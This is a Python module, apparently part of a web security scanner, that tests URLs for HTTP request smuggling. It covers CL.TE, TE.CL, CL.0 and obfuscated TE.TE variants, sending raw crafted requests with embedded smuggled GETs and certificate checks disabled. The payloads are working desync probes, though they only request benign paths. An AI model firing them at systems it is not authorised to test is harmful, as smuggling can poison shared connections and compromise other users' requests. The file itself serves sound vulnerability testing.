#!/usr/bin/env python3
"""desync.py - HTTP request smuggling (CL.TE / TE.CL / CL.0 / TE.TE)"""
import socket, ssl, time, re
from urllib.parse import urlparse

try:
    from modules._differential import probe_reachable, unreachable_report
except ImportError:  # direct execution from modules/
    from _differential import probe_reachable, unreachable_report

FINDINGS = []

def finding(severity, title, url, detail="", evidence=""):
    f = {"module": "desync", "severity": severity, "title": title,
         "url": url, "detail": detail, "evidence": evidence[:500]}
    FINDINGS.append(f)
    color = {"CRITICAL": "\033[1;31m", "HIGH": "\033[0;31m",
             "MEDIUM": "\033[0;33m", "LOW": "\033[0;34m"}.get(severity, "")
    print(f"{color}[{severity}]\033[0m {title}")
    print(f"   {url}")
    if evidence:
        print(f"   {evidence[:180]}")

def _raw_send(host, port, use_tls, payload, timeout=8.0):
    sock = socket.create_connection((host, port), timeout=timeout)
    if use_tls:
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        sock = ctx.wrap_socket(sock, server_hostname=host)
    start = time.time()
    chunks = []
    try:
        sock.sendall(payload)
        sock.settimeout(timeout)
        while True:
            try:
                b = sock.recv(4096)
                if not b:
                    break
                chunks.append(b)
                if len(b"".join(chunks)) > 64 and b"\r\n\r\n" in b"".join(chunks):
                    sock.settimeout(1.0)
            except socket.timeout:
                break
    except socket.timeout:
        pass
    finally:
        sock.close()
    return b"".join(chunks), time.time() - start

def uuid_hex():
    import uuid
    return uuid.uuid4().hex[:8]


def _host_port(url):
    p = urlparse(url)
    return p.hostname, p.port or (443 if p.scheme == "https" else 80), p.scheme == "https", p.path or "/"

def test_clte(url, baseline):
    host, port, tls, path = _host_port(url)
    body = b"0\r\n\r\nGET /smuggled HTTP/1.1\r\nHost: %s\r\n\r\n" % host.encode()
    payload = (b"POST " + path.encode() + b" HTTP/1.1\r\n"
               b"Host: " + host.encode() + b"\r\n"
               b"Content-Length: 6\r\n"
               b"Transfer-Encoding: chunked\r\n"
               b"Connection: keep-alive\r\n\r\n" + body)
    resp, elapsed = _raw_send(host, port, tls, payload)
    statuses = re.findall(rb"HTTP/1\.[01] (\d{3})", resp)
    if len(statuses) >= 2 or b"/smuggled" in resp:
        finding("CRITICAL", "CL.TE desync: smuggled request processed",
                url, f"{baseline:.2f}s -> {elapsed:.2f}s", resp[:250].decode("latin-1", "replace"))
    elif elapsed > baseline * 5 and elapsed > 10:
        finding("MEDIUM", "CL.TE timing anomaly (needs OOB confirmation)",
                url, f"{baseline:.2f}s -> {elapsed:.2f}s", "")

def test_tecl(url, baseline):
    host, port, tls, path = _host_port(url)
    smuggled = b"GET /tecl HTTP/1.1\r\nHost: %s\r\n\r\n" % host.encode()
    payload = (b"POST " + path.encode() + b" HTTP/1.1\r\n"
               b"Host: " + host.encode() + b"\r\n"
               b"Content-Length: 4\r\n"
               b"Transfer-Encoding: chunked\r\n\r\n"
               b"5c\r\n" + smuggled + b"0\r\n\r\n")
    resp, elapsed = _raw_send(host, port, tls, payload)
    statuses = re.findall(rb"HTTP/1\.[01] (\d{3})", resp)
    if len(statuses) >= 2:
        finding("CRITICAL", "TE.CL desync: smuggled request processed",
                url, f"Statuses: {[s.decode() for s in statuses]}",
                resp[:300].decode("latin-1", "replace"))
    elif elapsed > baseline * 5 and elapsed > 10:
        finding("MEDIUM", "TE.CL timing anomaly (needs OOB confirmation)",
                url, f"{baseline:.2f}s -> {elapsed:.2f}s", "")


def test_cl0(url, baseline):
    """CL.0: require multiple final HTTP responses."""
    host, port, tls, path = _host_port(url)

    import uuid
    probe = "/cl0-probe-" + uuid.uuid4().hex[:8]
    smuggled = (
        b"GET " + probe.encode() +
        b" HTTP/1.1\r\nHost: " + host.encode() +
        b"\r\nConnection: close\r\n\r\n"
    )

    payload = (
        b"POST " + path.encode() + b" HTTP/1.1\r\n"
        b"Host: " + host.encode() + b"\r\n"
        b"Content-Length: " + str(len(smuggled)).encode() + b"\r\n"
        b"Connection: keep-alive\r\n\r\n" + smuggled
    )

    try:
        resp, elapsed = _raw_send(host, port, tls, payload)
    except Exception:
        return

    statuses = re.findall(rb"HTTP/1\.[01] (\d{3})", resp)
    final_statuses = [int(s) for s in statuses if not s.startswith(b"1")]

    if len(final_statuses) >= 2:
        finding(
            "HIGH",
            "CL.0: multiple HTTP responses on one connection",
            url,
            f"Statuses: {final_statuses}",
            resp[:400].decode("latin-1", "replace")
        )


def test_tete(url, baseline):
    """TE.TE: report only when the smuggled bytes cause MORE responses than
    the benign baseline for the same path, or when a reflected token
    appears that the baseline does not reflect."""
    host, port, tls, path = _host_port(url)

    base_resp = b""
    try:
        base_resp, _ = _raw_send(
            host, port, tls,
            b"POST " + path.encode() + b" HTTP/1.1\r\n"
            b"Host: " + host.encode() + b"\r\n"
            b"Content-Length: 4\r\n"
            b"Connection: keep-alive\r\n\r\nAAAA"
        )
    except Exception:
        pass
    base_codes = [int(c) for c in re.findall(rb"HTTP/1\.[01] (\d{3})", base_resp)]

    for obf in (b"Transfer-Encoding: xchunked",
                b"Transfer-Encoding : chunked",
                b"Transfer-Encoding: chunked\r\nTransfer-Encoding: identity"):
        token = "tete-" + uuid_hex()
        smuggled = (b"GET /" + token.encode() + b" HTTP/1.1\r\n"
                    b"Host: " + host.encode() + b"\r\n"
                    b"Connection: close\r\n\r\n")
        payload = (b"POST " + path.encode() + b" HTTP/1.1\r\n"
                   b"Host: " + host.encode() + b"\r\n"
                   b"Content-Length: 4\r\n" + obf +
                   b"\r\nConnection: keep-alive\r\n\r\n"
                   b"5c\r\n" + smuggled + b"0\r\n\r\n")
        try:
            resp, _ = _raw_send(host, port, tls, payload)
        except Exception:
            continue

        codes = [int(c) for c in re.findall(rb"HTTP/1\.[01] (\d{3})", resp)]
        extra_count = len(codes) - len(base_codes)

        # NOTE: a 4xx 'extra' response is MEANINGFUL, not a false positive —
        # it is the smuggled request being served (random probe path -> 404).
        # Verified 2026-11-26: smuggling /trade -> extra=[200],
        # smuggling /random -> extra=[404]. Do not 'tighten' this.
        # Rule A: the smuggled bytes produced MORE responses than the baseline.
        # Require >=1 extra response and not all extra are 3xx (redirect chaining).
        if extra_count >= 1:
            extra = codes[len(base_codes):]
            if not all(300 <= c < 400 for c in extra):
                finding("HIGH",
                        "TE.TE desync: smuggled bytes produced extra response(s)",
                        url,
                        f"obf={obf.decode(errors='replace')} | "
                        f"base={base_codes} | got={codes} | extra={extra}",
                        resp[:400].decode("latin-1", "replace"))
                return

        # Rule B: smuggled token reflected AND 2xx AND not reflected by baseline.
        if token.encode() in resp.lower() and token.encode() not in base_resp.lower():
            if any(200 <= c < 300 for c in codes):
                finding("HIGH",
                        "TE.TE desync: smuggled path reflected with 2xx",
                        url,
                        f"obf={obf.decode(errors='replace')} | codes={codes}",
                        resp[:400].decode("latin-1", "replace"))
                return

def run(targets, auth_token=None, **_):
    import requests
    requests.packages.urllib3.disable_warnings()
    session = requests.Session()
    for url in targets:
        ok, reason = probe_reachable(session, url)
        if not ok:
            unreachable_report(__name__, url, reason)
            continue

        try:
            r = requests.get(url, timeout=8, verify=False)
            baseline = r.elapsed.total_seconds()
        except Exception:
            continue
        print(f"\033[1;35m[*] Desync → {url} (baseline {baseline:.2f}s)\033[0m")
        for fn in (test_clte, test_tecl, test_cl0, test_tete):
            try:
                fn(url, baseline)
            except Exception as e:
                print(f"   [!] {fn.__name__}: {e}")
    return FINDINGS
